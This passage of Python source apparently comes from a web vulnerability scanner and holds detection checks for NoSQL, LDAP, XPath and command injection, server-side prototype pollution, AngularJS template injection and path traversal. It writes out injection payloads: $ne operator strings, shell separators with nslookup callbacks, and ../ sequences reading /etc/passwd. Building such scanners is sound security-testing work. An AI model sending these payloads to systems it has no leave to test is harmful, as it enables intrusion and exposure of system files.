# The value was refused by the schema or as an ObjectId (the drivers of Node, Python, Java, Go, Ruby, C# and PHP) before
# a query was made, or stored and refused by an index: it stayed data
MONGO_DATA_ERRORS = re.compile(
    r"(?i)CastError: Cast to|E11000 duplicate key|input must be a 24 character hex string|"
    r"Argument passed in must be a (?:single )?string of 12 bytes|is not a valid ObjectId|"
    r"invalid hexadecimal representation of an ObjectId|the provided hex string is not a valid ObjectID|"
    r"is not a valid object id\b|is not a valid 24 digit hex string|Error parsing ObjectId string")
# Generic JS/Python syntax errors: only a weak hint (any JSON parser or template can say this).
MONGO_WEAK = re.compile(r"(?i)SyntaxError: (?:unterminated string|missing|invalid|unexpected)|unterminated string literal")
# ... and never a hint when the message comes from a JSON parser or Python itself.
_NOT_MONGO_SYNTAX = re.compile(r"(?i)JSON|Traceback \(most recent|File \"[^\"]+\.py\"|invalid syntax|Unexpected (?:token|end)")
NOSQLI_AND = (("' && '1'=='1", "' && '1'=='2"), ("' && 'bw'=='bw", "' && 'bw'=='wb"))     # (true, false)
NOSQLI_OR = (("'||'1'=='1", "'||'1'=='2"), ("'||'bw'=='bw", "'||'bw'=='wb"))              # (true, false)


def _op_request(base: Base, ip: InsertionPoint, op: str, val: str | list[str],
                **more: str) -> Optional[tuple[str, list, bytes]]:
    """The base request with ``ip`` replaced by the operator ``{op: val}`` — a JSON object
    in a JSON body, ``name[op]=val`` in a query string / urlencoded body (``name[op][]=val`` for a list of one).
    ``more``: further operators beside it."""
    ops = {op: val, **more}
    if ip.layers:
        return None
    url, headers, body = base.url, list(base.headers), base.body
    if ip.kind == "json":
        obj = json.loads(body)
        if ip.path:
            _json_set(obj, ip.path, ops)
        else:
            obj[ip.name] = ops
        return url, headers, json.dumps(obj).encode("utf-8")
    if ip.kind in ("query", "body"):
        src = urlsplit(url).query if ip.kind == "query" else body.decode("utf-8", "replace")
        pairs = [(f"[{o}][]", v[0]) if isinstance(v, list) else (f"[{o}]", v) for o, v in ops.items()]
        new = _replace_part(src, ip.index, lambda p: "&".join(f"{p.split('=', 1)[0]}{k}={_enc(v)}" for k, v in pairs))
        if new is None:
            return None
        if ip.kind == "query":
            sp = urlsplit(url)
            return urlunsplit((sp.scheme, sp.netloc, sp.path, new, sp.fragment)), headers, body
        return url, headers, new.encode("utf-8")
    return None


def _same_as_baseline(c: Ctx, r: Resp, payloads: list[str]) -> bool:
    if r.error or r.status != c.baseline.status:
        return False
    return not c.stable or similar(r, c.baseline, payloads)


def _success_like(c: Ctx, r: Resp, payloads: list[str]) -> bool:
    """An answer that is no error and differs from the (failed) baseline: another status
    (401 → 200 / 302), a new session cookie, or - on a stable page - another body."""
    if r.error or r.status is None or r.status >= 400 or MONGO_ERRORS.search(r.text) or MONGO_DATA_ERRORS.search(r.text):
        return False
    b = c.baseline
    if r.status != b.status or (r.header("set-cookie") and not b.header("set-cookie")):
        return True
    return c.stable and not similar(r, b, payloads)


_OP_CONTROLS = 12              # more controls after a hit: the page must keep failing
_OP_CONTROLS_MIN = 6           # controls that must have failed like the baseline for a "firm" finding
_OP_REFUSED = (400, 403, 406, 422)     # the request was turned down before anything was looked up


async def _nosqli_operator(c: Ctx, ip: InsertionPoint, seen: list[Resp]) -> None:
    """``$ne`` succeeds where the original value failed, ``$eq`` with an unknown value does not.

    A page that changes by itself does the same by chance, so the hit is checked again. A second ``$ne`` would be one
    more successful login on the target; instead controls that must FAIL are repeated with fresh values. Half of them
    hold ``$ne`` too (``{"$ne": x, "$eq": y}`` finds nothing), so a filter that answers the operator's name with a page
    of its own shows. A control that looks like a success drops the hit; so does one of ``seen`` (answers to the value
    with a stray quote or bracket, already there) that is the page ``$ne`` got.

    At most two requests can succeed: ``$ne`` and ``$regex``, or ``$nin`` when ``$regex`` clearly did not (it failed
    like the baseline or was refused). ``$regex`` goes out before the controls: they may use up a rate limit. An answer
    that says nothing (429, 5xx, lost) may hide a login, so nothing more is tried and the hit is a candidate. When both
    clearly fail, the answer to ``$ne`` was a single event that nothing repeats, and is not reported."""
    if ip.kind not in ("json", "query", "body") or ip.layers:
        return
    rv = "bw" + _rand(8)
    pl = [rv, "$ne", "$eq", "$regex", "$nin"]

    async def go(op: str, val: str | list[str], **more: str) -> Resp:
        return await c.send(*_op_request(c.base, ip, op, val, **more))

    async def control(with_ne: bool) -> tuple[Resp, list[str]]:
        v = "bw" + _rand(8)
        # $eq last: a parser that keeps one operator per field keeps the last one, which must fail too
        return await (go("$ne", rv, **{"$eq": v}) if with_ne else go("$eq", v)), [*pl, v]

    r_ne = await go("$ne", rv)
    if not _success_like(c, r_ne, pl):
        return
    r_eq, pe = await control(True)
    if not _same_as_baseline(c, r_eq, pe) or similar(r_ne, r_eq, pe):
        return
    if any(similar(r_ne, r, pl) and r.header("location") == r_ne.header("location") for r in seen):
        return
    second = None                        # (operator, answer) of the one that agrees with $ne
    for op, val in (("$regex", ".*"), ("$nin", [rv])):
        r2 = await go(op, val)
        if r2.error == CANCELLED:
            return
        if _success_like(c, r2, pl) and not similar(r2, r_eq, pe):
            second = op, r2
            break
        if not _same_as_baseline(c, r2, pl) and r2.status not in _OP_REFUSED:
            break
    else:
        return
    failed = 0
    for i in range(_OP_CONTROLS):
        r, pe = await control(i % 2 == 1)
        if _success_like(c, r, pe):
            return
        failed += _same_as_baseline(c, r, pe)      # a block or an error says nothing
    sure = second is not None and failed >= _OP_CONTROLS_MIN and r2.status == r_ne.status
    shape = (f'{{"$ne": "{rv}"}}' if ip.kind == "json" else f"{ip.name}[$ne]={rv}")
    c.report("nosqli", ip, shape,
             f"operator injection: $ne → {r_ne.status}, {len(r_ne.text)} B (baseline {c.baseline.status}, "
             f"{len(c.baseline.text)} B); $eq control → baseline-like, {failed} of {_OP_CONTROLS} more controls too; "
             + (f"{op} → {r2.status}, also differs from the control" if second
                else f"{op} → {r2.error or r2.status}, no clear answer")
             + ("" if sure else "; candidate, confirm manually: the controls or the second operator were not clear"),
             r_ne, "firm" if sure else "tentative")


async def check_nosqli(c: Ctx, ip: InsertionPoint) -> None:
    seen: list[Resp] = []
    if not MONGO_ERRORS.search(c.baseline.text):
        for q in ("'", '"', "\\", "{", "$", "';"):
            r = await c.attack(ip, ip.value + q)
            seen.append(r)
            m = None if MONGO_DATA_ERRORS.search(r.text) else MONGO_ERRORS.search(r.text)
            if m:
                c.report("nosqli", ip, ip.value + q, f"error-based: {_snippet(r.text, m.group(0))}", r, "firm")
                return
            w = MONGO_WEAK.search(r.text)
            if (w and not _NOT_MONGO_SYNTAX.search(r.text) and not _other_language(c, r.text)
                    and not MONGO_WEAK.search(c.baseline.text)):
                c.report("nosqli", ip, ip.value + q,
                         f"generic syntax error (no Mongo-specific signature): {_snippet(r.text, w.group(0))}",
                         r, "tentative")
                return
    if c.stable:
        # AND: true ≈ baseline, false differs. OR: false ≈ baseline, true differs. Two
        # independent pairs of one form must both hold; reflections are removed first.
        same = await _bool_same(c)
        for forms, mode in ((NOSQLI_AND, "&&"), (NOSQLI_OR, "||")):
            last = None
            pl = [x for pair in forms for x in pair]
            for t, f in forms:
                rt = await c.attack(ip, ip.value + t)
                rf = await c.attack(ip, ip.value + f)
                keep, other = (rt, rf) if mode == "&&" else (rf, rt)
                prev = None if last is None else (last[3] if mode == "&&" else last[2])
                if (same(keep, c.baseline, [t, f]) and not same(other, c.baseline, [t, f])
                        and not same(rf, rt, [t, f]) and (prev is None or same(other, prev, pl))):
                    last = (t, f, rt, rf)
                else:
                    last = None
                    break
            sure = None
            if last:
                t, f, rt, rf = last
                and_ = mode == "&&"
                sure = await _bool_repeats(c, ip, "' && '{a}'=='{b}" if and_ else "'||'{a}'=='{b}", and_, same,
                                           (f, rf) if and_ else (t, rt))
            if sure:
                c.report("nosqli", ip, ip.value + t,
                         f"boolean JS ({mode}): '{t}' → {rt.status}, {len(rt.text)} B; '{f}' → {rf.status}, "
                         f"{len(rf.text)} B; baseline {c.baseline.status}, {len(c.baseline.text)} B{_repeat_note(sure)}",
                         rt if mode == "||" else rf, sure)
                return
    await _nosqli_operator(c, ip, seen)
    # (time-based $where sleep: check_nosqli_time, run later on its own)


# -- LDAP and XPath injection ----------------------------------------------------------------
async def _syntax_error(c: Ctx, ip: InsertionPoint, itype: str, probes: tuple[str, ...], errors: re.Pattern) -> bool:
    """Error-based: a character that breaks the syntax brings the library's error text, harmless letters do not, four
    times in turns (a page that shows such a text now and then is no finding). +7 requests, only after a first hit."""
    if any(errors.search(b.text) for b in (c.baseline, c.baseline2) if b is not None):
        return False

    async def hit(suffix: str) -> tuple[Resp, Optional[re.Match]]:
        r = await c.attack(ip, ip.value + suffix)
        return r, None if passive.SQL_ERRORS.search(r.text) else errors.search(r.text)

    for q in probes:
        for _ in range(4):
            r, m = await hit(q)
            if not m or (await hit(_consonants(3)))[1]:
                break
        else:
            c.report(itype, ip, ip.value + q, f"error-based: {_snippet(r.text, m.group(0))}", r, "firm")
            return True
    return False


def _consonants(n: int) -> str:
    return "".join(random.sample("bcdfghjkmnpqrstvwxz", n))


async def _condition(c: Ctx, ip: InsertionPoint, itype: str, same, form: Callable[[bool, int], str], base_side: bool,
                     what: str, controls: tuple[tuple[str, Optional[bool]], ...] = (), how: str = "with fresh values",
                     variants: int = 2) -> tuple[bool, bool]:
    """Boolean-based: ``form(condition, variant)`` is the whole value to send; ``base_side`` is the condition that must
    answer like the baseline. The first two variants must hold, then the repeats with any (``_bool_repeats``). The other side is sent
    first: on a page that ignores the value a form costs one request. ``controls``: whole values whose answer is known if
    the payload is read as assumed (True: like the baseline, False: like the other side, None: only not like the
    baseline), sent once after a first hit. An answer like neither side (a stray 502) is asked for again, once; if it is
    lost again, for one control at most, the hit is a candidate.
    The two sides should be alike in length and in the number of special characters: a limit on either is no condition.
    (reported, the first answer of the other side differs from the baseline)."""
    last: Optional[tuple[str, Resp]] = None
    for variant in (0, 1):
        vo = form(not base_side, variant)
        ro = await c.attack(ip, vo)
        if ro.error or same(ro, c.baseline, _echoes(ip, vo)):
            return False, last is not None
        vk = form(base_side, variant)
        rk = await c.attack(ip, vk)
        if (rk.error or not same(rk, c.baseline, _echoes(ip, vk)) or same(ro, rk, _echoes(ip, vo, vk))
                or last and not same(ro, last[1], _echoes(ip, vo, last[0]))):
            return False, True
        last = vo, ro
    lost = 0
    for value, like_base in controls:
        for retry in (False, True):
            r = await c.attack(ip, value)
            base = not r.error and same(r, c.baseline, _echoes(ip, value))
            other = not r.error and same(r, ro, _echoes(ip, value, vo))
            if base if like_base else not base and (other or like_base is None and not r.error):
                break
            if base or other:            # the answer of the wrong side
                return False, True
            if retry:                    # neither side twice: only a lost answer is no answer, and only one of them
                lost += 1
                if lost > 1 or not r.error and r.status not in _LOST:
                    return False, True

    def fresh(cond: bool) -> str:
        return form(cond, random.randrange(variants))
    sure = await _bool_repeats(c, ip, fresh, base_side, same, (vo, ro))
    if sure == "tentative":              # some answers did not fit: chance has to get through a second round too
        sure = await _bool_repeats(c, ip, fresh, base_side, same, (vo, ro)) and "tentative"
    if not sure:
        return False, True
    if lost:
        sure = "tentative"
    (vt, rt), (vf, rf) = ((vk, rk), (vo, ro)) if base_side else ((vo, ro), (vk, rk))
    c.report(itype, ip, vo, f"boolean-based ({what}): true '{vt}' → {rt.status}, {len(rt.text)} B; false '{vf}' → "
             f"{rf.status}, {len(rf.text)} B; baseline {c.baseline.status}, {len(c.baseline.text)} B, same as "
             f"{'true' if base_side else 'false'}{_repeat_note(sure, how)}", ro, sure)
    return True, True


_LOST = (429, 502, 503, 504)   # says nothing about the value; a 500 may be the page's own answer to it
_FRESH_CONTROLS = 8            # for a condition with few spellings: values never sent before, whose answer is known


def _hex(s: str) -> str:
    return "".join(f"\\{b:02x}" for b in s.encode("utf-8", "surrogateescape"))       # RFC 4515: \61 is "a"


def _spellings(v: str) -> list[tuple[str, str, str]]:
    """(true, false, the false one in plain letters) in the filter's own spelling: ``v`` as hex escapes with a
    wildcard, and the same with two neighbouring letters swapped. Fewer than two pairs: ``v`` is too short or too uniform for this test.

    Both sides hold the same escapes, so nothing that looks for words or numbers, or counts characters, can tell them
    apart: to an OR search ``\\61\\6c`` is "61" and "6c". The letters beside the wildcard stay (``6c*`` is a prefix
    search), and every pair swaps at another place: a search that reads only the first or last words sees a swap only
    where it cuts it in two, which is one place. The wildcard is inside the value when that gives enough pairs.

    The pairs depend only on ``v``: a page that stores what it gets then knows both sides after a first scan, or
    neither. With random ones only the true side would be known, and answer like the (known) original."""
    try:
        v.encode("utf-8", "surrogateescape")
    except UnicodeEncodeError:           # half an emoji, "\\ud83d" in JSON: it has no bytes to write as escapes
        return []
    n, pairs = len(v), []
    for i in range(n - 1):
        places = [p for p in range(n + 1) if p < i or p > i + 2]
        if places and v[i].lower() != v[i + 1].lower():
            at = min(places, key=lambda p: (p in (0, n), abs(2 * p - n)))
            swapped = v[:i] + v[i + 1] + v[i] + v[i + 2:]
            pairs.append((at in (0, n), *(f"{_hex(t[:at])}*{_hex(t[at:])}" for t in (v, swapped)), swapped))
    inside = [p for p in pairs if not p[0]]
    return [p[1:] for p in (inside if len(inside) > 1 else pairs)]


def _one_letter_off(v: str, first: bool) -> str:
    """As long as the ``_spellings`` of ``v``, but the escape of its first or last letter is that many plain letters."""
    if first:
        return f"{_consonants(len(_hex(v[0])))}*{_hex(v[1:])}"
    return f"{_hex(v[0])}*{_hex(v[1:-1])}{_consonants(len(_hex(v[-1])))}"


def _ldap_condition(true: bool, variant: int) -> str:
    """A filter that is always true or always false. The two sides differ only in ``|`` and ``&``, and the variants
    swap them: a block on one of the characters does not look like a condition. Variant 2 is
    variant 0 the other way round: a search with operators of its own that skips the parentheses reads one of the two
    orders in another way (``& unknown *`` as "or anything")."""
    r = "bw" + _consonants(6)
    if variant == 1:
        return f"(&(objectClass=*)(!(cn={r})))" if true else f"(|(cn={r})(!(objectClass=*)))"
    return f"({'|' if true else '&'}{f'(cn={r})(objectClass=*)' if variant else f'(objectClass=*)(cn={r})'})"


async def check_ldapi(c: Ctx, ip: InsertionPoint) -> None:
    """The value is taken to be in ``(attribute=VALUE)``, alone or in an ``&`` / ``|`` list. 6 requests on a page that
    ignores the value, at most 11 without a hit.

    Not found when the library's error is hidden and the filter is a lone ``(attribute=VALUE)`` where the value finds
    something but has no two pairs of ``_spellings`` (one or two characters, "aaa"), or on an integer attribute
    (``uidNumber`` has no wildcard match), or the value finds nothing there and in that attribute
    no entry has an "e", none an "a", or one has "45" or "65" (phone numbers)."""
    v = ip.value
    if await _syntax_error(c, ip, "ldapi", ("(", "\\"), LDAP_ERRORS) or not c.stable:
        return
    same = await _bool_same(c)
    matches = bool(v)                    # the value may find something: a condition can take that away
    pairs = _spellings(v) if len(v) <= 100 else []
    if len(pairs) > 1:
        # Only an LDAP filter that takes both the escapes and the wildcard still finds the value; with two letters
        # swapped it finds nothing, just as unknown words and the plain swapped value do. A page that always shows the
        # nearest match, or some match, answers those in another way. The value with its first or last letter replaced
        # finds nothing either, but a search for any few characters in a row still finds what it found. These are new in
        # every request: the pairs are few, and a page that picks its text per URL (a cache) repeats its answers to them.
        # They are as long as the pairs, for a page with a length limit. The one that keeps all letters is longer, so it
        # may be refused, but not find what the value finds.
        nothing = ("bw" + _consonants(6), _consonants(6), pairs[0][2], pairs[1][2],
                   *(_one_letter_off(v, i % 2 == 1) for i in range(_FRESH_CONTROLS)))
        controls = (*((x, False) for x in nothing), (f"{_hex(v[0])}*{_hex(v[1:] + _consonants(4))}", None))
        hit, matches = await _condition(c, ip, "ldapi", same, lambda t, n: pairs[n][not t], True,
                                        "hex escapes and a wildcard", controls,
                                        "in mixed order", len(pairs))
        if hit:
            return
    elif v:
        unknown = "bw" + _consonants(6)
        r = await c.attack(ip, unknown)
        matches = not r.error and not same(r, c.baseline, _echoes(ip, unknown))

    async def inject(start: str, end: Callable[[], str], base_side: bool, what: str) -> bool:
        def form(cond: bool, variant: int) -> str:
            return f"{start}){_ldap_condition(cond, variant)}({end()}"
        return (await _condition(c, ip, "ldapi", same, form, base_side, what,
                                 tuple((form(t, 2), t == base_side) for t in (True, False)), variants=3))[0]

    if matches and await inject(v, lambda: "objectClass=*", True, "&"):
        return
    if await inject(v, lambda: f"cn=bw{_consonants(6)}", False, "|") or matches:
        return
    # The value finds nothing (a failed login, an empty search): a wildcard in its place does.
    if await inject("*", lambda: "objectClass=*", False, "wildcard, &"):
        return
    # A lone filter: every value with an "e" (\65, \45). False are other letters, new in every request. The controls:
    # *45* and *65* are what is left where a backslash is dropped (LIKE, fnmatch), "%" is what \45 means as an octal
    # escape (a JS or PCRE regex), and an "a" finds something too: there are only two ways to write the "e", and a page
    # that picks its text per URL (a cache) repeats its answers to them.
    def other() -> str:
        return f"*{_hex(_consonants(4))}*"
    await _condition(c, ip, "ldapi", same, lambda t, n: ("*\\45*" if n else "*\\65*") if t else other(), False,
                     "wildcard and hex escape",
                     (("*%*", True), ("*45*", True), ("*65*", True), ("*\\61*", None), ("*\\41*", None),
                      *((other(), True) for _ in range(_FRESH_CONTROLS))), "in mixed order")


def _xpath_condition(true: bool, variant: int) -> str:
    """Always true or always false, with functions XPath has and SQL cannot parse (``string-length(`` is
    "string minus length(" there), so an SQL injection answers both sides with the same error."""
    w = _consonants(random.randint(3, 6))
    if variant:
        return f"starts-with('{w}','{w[:2] if true else w[1::-1]}')"
    return f"string-length('{w}')={len(w) if true else len(w) + random.choice((-1, 1))}"


# The value in a string literal, alone or as the last argument of a function / inside parentheses, per quote.
_XPATH_AND = ("' and {} and 'a'='a", "') and {} and contains('a','a", '" and {} and "a"="a', '") and {} and contains("a","a')
_XPATH_OR = ("' or {} or 'a'='b", "') or {} or contains('a','b", '" or {} or "a"="b', '") or {} or contains("a","b')


async def check_xpathi(c: Ctx, ip: InsertionPoint) -> None:
    """The value is taken to be in a string literal (also in parentheses or as the last argument of a function) or, for
    digits, a bare number. 7 requests on a page that ignores the value (8 for a number), at most 14 (16) without a
    hit."""
    v = ip.value
    if await _syntax_error(c, ip, "xpathi", ("'", '"'), XPATH_ERRORS) or not c.stable:
        return
    same = await _bool_same(c)
    number = v.isdigit()

    async def holds(start: str, form: str, base_side: bool) -> tuple[bool, bool]:
        return await _condition(c, ip, "xpathi", same, lambda t, n: start + form.format(_xpath_condition(t, n)),
                                base_side, form.format("…"))

    hit, moved = await holds(v, _XPATH_AND[0], True)
    if hit:
        return
    # "and" takes away what the value finds; "or" adds something when the page shows no match. The value alone may still
    # match then, as the user name of a failed login does, and "or" would let it in on both sides: an unknown value goes
    # in front of it.
    unknown = str(random.randrange(10**8, 10**9)) if number else "bw" + _consonants(6)
    if moved:                            # a match is gone, or only the syntax is broken: the unknown value tells
        r = await c.attack(ip, unknown)
        if not r.error and not same(r, c.baseline, _echoes(ip, unknown)):
            for form in _XPATH_AND[1:] + ((" and {}",) if number else ()):
                if (await holds(v, form, True))[0]:
                    return
            return
    for form in _XPATH_OR + ((" or {}",) if number else ()):
        if (await holds(unknown, form, False))[0]:
            return


# -- server-side prototype pollution -------------------------------------------------------
SSPP_WARNING = ("WARNING: the scan changed the server's state (Object.prototype of the running process). "
                "A reset request was sent; {reset}. Restart the application if the change persists.")
_PROTO_FORMS = (("__proto__", lambda props: {"__proto__": props}),
                ("constructor.prototype", lambda props: {"constructor": {"prototype": props}}))
_BROKEN_JSON = b'{"bw":"x",'


def _is_json(text: str) -> bool:
    try:
        json.loads(text)
        return True
    except (ValueError, RecursionError):           # nested too deep to read
        return False


def _indented(text: str, n: int) -> bool:
    """Pretty-printed JSON whose top-level keys sit exactly ``n`` spaces in."""
    return bool(re.search(r"\n {%d}(?! )\S" % n, text)) and _is_json(text)


async def check_sspp(c: Ctx, ip: InsertionPoint) -> None:
    """Harmless detection (PortSwigger): ``json spaces`` changes the indentation of later JSON
    responses; ``status`` changes the status of a deliberately broken JSON body. Every
    probe is reverted. Run serially, once per request, with nothing else of the scan on
    the wire."""
    from blackwall import config
    try:
        orig = json.loads(c.base.body)
    except ValueError:
        return
    if not isinstance(orig, dict):
        return

    def poisoned(wrap, props: dict) -> bytes:
        return json.dumps({**orig, **wrap(props)}).encode("utf-8")

    async def pollute(wrap, props: dict, probe: bytes, clean) -> Optional[tuple[Optional[Resp], Resp, bool]]:
        """Pollute, send ``probe``, reset, send ``probe`` again: (answer while polluted, answer after the reset, the
        reset is verified). A polluting request without an answer may still have worked, so it is reset too (the first
        answer is then None). None: the polluting request was never sent."""
        not_sent = (CANCELLED, config.BLOCKED_REASON)
        r1 = seen = None
        try:
            r1 = await c.send_body(poisoned(wrap, props))
            if r1.error in not_sent:
                return None
            if not r1.error:
                seen = await c.send_body(probe)
        finally:
            # r1 is None when the engine stops while the polluting request waits for its answer: it may have arrived
            if r1 is None or r1.error not in not_sent:
                await c.send_body(poisoned(wrap, dict.fromkeys(props, "")), cleanup=True)
            if r1 is not None and r1.error not in not_sent:
                after = await c.send_body(probe, cleanup=True)
        return seen, after, not after.error and clean(after)

    def unverified(label: str, after: Resp) -> None:
        c.log(f"sspp: {label} of {c.base.url} was polluted and a reset was sent, but the reset could not be verified "
              f"({after.error or f'status {after.status}'}): restart the application if it behaves oddly")

    # A. json spaces ------------------------------------------------------------------
    n = random.randint(5, 10)                      # JSON.stringify caps the indent at 10
    if _is_json(c.baseline.text) and not _indented(c.baseline.text, n):
        for label, wrap in _PROTO_FORMS:
            got = await pollute(wrap, {"json spaces": n}, c.base.body,
                                lambda r: _is_json(r.text) and not _indented(r.text, n))
            if got is None:
                return
            seen, after, restored = got
            if seen is not None and _indented(seen.text, n):
                reset = ("the indentation went back to normal" if restored
                         else "the indentation did NOT go back to normal" if _indented(after.text, n)
                         else "whether the indentation went back to normal could NOT be verified")
                c.report("sspp", ip, poisoned(wrap, {"json spaces": n}).decode()[:300],
                         f"{label}: after the polluting request, the unmodified request returned JSON "
                         f"indented by {n} spaces (baseline: not indented).\n" + SSPP_WARNING.format(reset=reset),
                         seen, "firm")
                return
            if not restored:
                unverified(label, after)
            if seen is None:
                return
    # B. status ----------------------------------------------------------------------------
    s0 = await c.send_body(_BROKEN_JSON)
    if s0.error or s0.status is None or s0.status == 555:
        return
    for label, wrap in _PROTO_FORMS:
        got = await pollute(wrap, {"status": 555, "statusCode": 555}, _BROKEN_JSON, lambda r: r.status != 555)
        if got is None:
            return
        seen, after, restored = got
        if seen is not None and seen.status == 555:
            reset = (f"the error status went back to {after.status}" if restored
                     else "the error status did NOT go back to normal" if after.status == 555
                     else "whether the error status went back to normal could NOT be verified")
            c.report("sspp", ip, poisoned(wrap, {"status": 555}).decode()[:300],
                     f"{label}: a broken JSON body answered {s0.status} before and {seen.status} after the "
                     f"polluting request.\n" + SSPP_WARNING.format(reset=reset), seen, "firm")
            return
        if not restored:
            unverified(label, after)
        if seen is None:
            return


# -- AngularJS client-side template injection ----------------------------------------------
_ANGULAR_PAGE = re.compile(r"(?i)\b(?:data-|x-)?ng[-:]app\b|angular(?:\.min)?\.js|angularjs")
_NG_APP_TAG = re.compile(r"(?i)<[a-z][^>]*\b(?:data-|x-)?ng[-:]app\b[^>]*>")
_RENDER_JS = ("(function(){var c=document.body?document.body.cloneNode(true):null;if(!c)return '';"
              "c.querySelectorAll('script,style,textarea,noscript').forEach(function(e){e.remove()});"
              "return c.textContent;})()")


def render_text(url: str, proxy: str, timeout: float = 15.0) -> str:
    """Text of ``url`` after headless Chromium (through Blackwall's proxy) has run its scripts."""
    from blackwall import cdp
    with cdp.Browser(proxy, timeout=timeout + 10, dismiss_dialogs=True) as b:
        s = b.new_page()
        # tool traffic, like the scan's own requests: a payload address must not become the base of the next scan
        b.call("Network.setExtraHTTPHeaders", {"headers": {"X-Blackwall-Source": "scanner"}}, s)
        mark = b.mark()
        b.call("Page.navigate", {"url": url}, s)
        b.wait_event("Page.loadEventFired", s, mark, timeout)
        time.sleep(1.0)                              # AngularJS bootstraps after DOMContentLoaded
        res = b.call("Runtime.evaluate", {"expression": _RENDER_JS, "returnByValue": True}, s)
    return str(res.get("result", {}).get("value") or "")


SLOW_SCAN = object()   # render() result: skipped because the scan is paced (delay_ms > 0)
_LOGIN_PAGE = re.compile(r"(?i)\b(?:log\s?in|sign\s?in|password|giriş|şifre)\b")


def _make_renderer(job: dict) -> Callable[[str], Awaitable[Optional[str]]]:
    async def render(url: str) -> Optional[str]:
        from blackwall import browser, config, launch
        if job.get("delay_ms"):
            return SLOW_SCAN       # the user asked for a slow scan: Chromium's own requests would ignore the pace
        if job.get("state", "running") != "running":
            return None
        try:
            port = int(os.environ.get("PROXY_PORT", "8080"))
            if not browser.find_browser() or not config.host_in_strict_scope(urlsplit(url).hostname or "", job["scope"]):
                return None
            with socket.create_connection((launch.proxy_host(), port), timeout=1):
                pass
            return await asyncio.to_thread(render_text, url, f"http://{launch.proxy_host()}:{port}")
        except Exception:  # noqa: BLE001 — no browser / proxy / render: the finding stays tentative
            return None
    return render


async def check_csti(c: Ctx, ip: InsertionPoint) -> None:
    canary = "bw" + _rand(8)
    r = await c.attack(ip, ip.value + canary)
    if canary not in r.text or _not_markup(r) or not (_ANGULAR_PAGE.search(r.text)
                                                       or _ANGULAR_PAGE.search(c.baseline.text)):
        return
    a, b = random.randint(101, 499), random.randint(501, 997)
    prod, expr = str(a * b), "{{%d*%d}}" % (a, b)
    if prod in c.baseline.text:
        return
    payload = ip.value + expr
    rr = await c.attack(ip, payload)
    if prod in rr.text:
        return                                       # evaluated server side: that is SSTI, not this check
    app = _NG_APP_TAG.search(rr.text)
    where = ""
    starts = _starts(rr.text, expr)
    for i, at in zip(starts, contexts(rr.text, starts)):
        if at.kind not in ("html", "attr"):
            continue
        if app and i >= app.start():
            where = "inside the ng-app region"
            break
        if not app and not where:
            where = "AngularJS is loaded but no ng-app was found (manual bootstrap?)"
    if not where:
        return
    ev = f"'{expr}' reflected raw {where}: {_snippet(rr.text, expr, 60)}"
    if ip.kind in ("query", "path") and c.base.method.upper() == "GET" and c.render is not None:
        text = await c.render(build(c.base, ip, payload)[0])
        if text is None:
            ev += "; no browser available to render it, verify by hand"
        elif text is SLOW_SCAN:
            ev += "; not rendered because a request delay is set (slow scan), verify by hand"
        elif prod in text:
            c.report("csti", ip, payload, ev + f"; Chromium rendered it (without a session): {a}*{b} = {prod}", rr, "firm")
            return
        elif _LOGIN_PAGE.search(text) and not _LOGIN_PAGE.search(c.baseline.text):
            ev += (f"; Chromium rendered the page without a session (unauthenticated) and landed on what looks "
                   f"like a login page, so {prod} could not appear: verify by hand while logged in")
        else:
            ev += (f"; Chromium rendered the page without a session (unauthenticated) but {prod} did not appear "
                   f"(CSP / ng-csp / not compiled, or the page needs a login?)")
    else:
        ev += "; not verified in a browser (only GET query/path points are rendered)"
    c.report("csti", ip, payload, ev, rr, "tentative")


async def check_cmdi(c: Ctx, ip: InsertionPoint) -> None:
    a, b = random.randint(1000, 9999), random.randint(1000, 9999)
    prod = str(a * b)
    if prod not in c.baseline.text:
        for sep in (";", "|", "||", "&&", "&", "\n"):
            p = f"{sep}echo $(({a}*{b})){sep if sep != chr(10) else ''}"
            r = await c.attack(ip, ip.value + p)
            if prod in r.text:
                c.report("cmdi", ip, ip.value + p, f"shell arithmetic {a}*{b} = {prod} returned: {_snippet(r.text, prod, 60)}", r, "firm")
                return
        # the last one: a value inside single quotes, where the shell reads nothing until they are closed
        for p in (f"$(echo $(({a}*{b})))", f"`echo $(({a}*{b}))`", f"&set /a {a}*{b}&", f"'&echo $(({a}*{b}))&echo '"):
            r = await c.attack(ip, ip.value + p)
            if prod in r.text:
                c.report("cmdi", ip, ip.value + p, f"{a}*{b} = {prod} returned", r, "firm")
                return
        # no shell: the value is split into a program and its arguments, so separators do nothing and the
        # value itself has to be the command
        for p in (f"expr {a} * {b}", f"cmd /c set /a {a}*{b}"):
            r = await c.attack(ip, p)
            if prod in r.text:
                c.report("cmdi", ip, p, f"the value runs as a command: {a}*{b} = {prod} returned", r, "firm")
                return
    # (time-based: check_cmdi_time, run later on its own)
    dom = c.oast_new(f"cmdi {ip.label}")
    if dom:
        for p in (f"||nslookup {dom}||", f";nslookup {dom};", f"$(nslookup {dom})", f"`nslookup {dom}`", f"&nslookup {dom}&",
                  f"'&nslookup {dom}&echo '"):
            await c.attack(ip, ip.value + p)


async def check_traversal(c: Ctx, ip: InsertionPoint) -> None:
    if _file_hit(c.baseline.text, PASSWD, WININI):
        return
    d = "../" * 8
    payloads: list[tuple[str, bool]] = [
        (d + "etc/passwd", False), ("/etc/passwd", False), ("....//" * 8 + "etc/passwd", False),
        ("..%2f" * 8 + "etc%2fpasswd", True), ("..%252f" * 8 + "etc%252fpasswd", True),
        (d + "etc/passwd%00.png", True), (d + "etc/passwd\x00.png", False),
        ("..\\" * 8 + "windows\\win.ini", False),
    ]
    if "/" in ip.value:   # prefix-preserving: /var/www/images/../../../etc/passwd
        payloads.append((ip.value.rsplit("/", 1)[0] + "/" + d + "etc/passwd", False))
    for p, raw in payloads:
        if "\x00" in p and any("\x00" in v for _k, v in build(c.base, ip, p)[1]):
            continue                  # no header can carry a NUL (a cookie): nothing would be sent
        r = await c.attack(ip, p, raw=raw)
        hit = _file_hit(r.text, PASSWD, WININI)
        if hit:
            c.report("path-traversal", ip, p, f"file content returned: {_snippet(*hit, 40)}", r, "firm")
            return


_XML_MISC = re.compile(r"\s+|<!--.*?-->|<\?.*?\?>", re.S)
_DTD_TOKEN = re.compile(r"<!--.*?-->|<\?.*?\?>|\"[^\"]*\"|'[^']*'|[\[\]>]", re.S)
_DTD_MAX = 20_000              # characters of a body in which its DOCTYPE is looked for


def _doctype(xml: str) -> tuple[int, bool, int]:
    """The DOCTYPE at the start of ``xml`` (behind the declaration): (where an entity declaration goes, whether that is
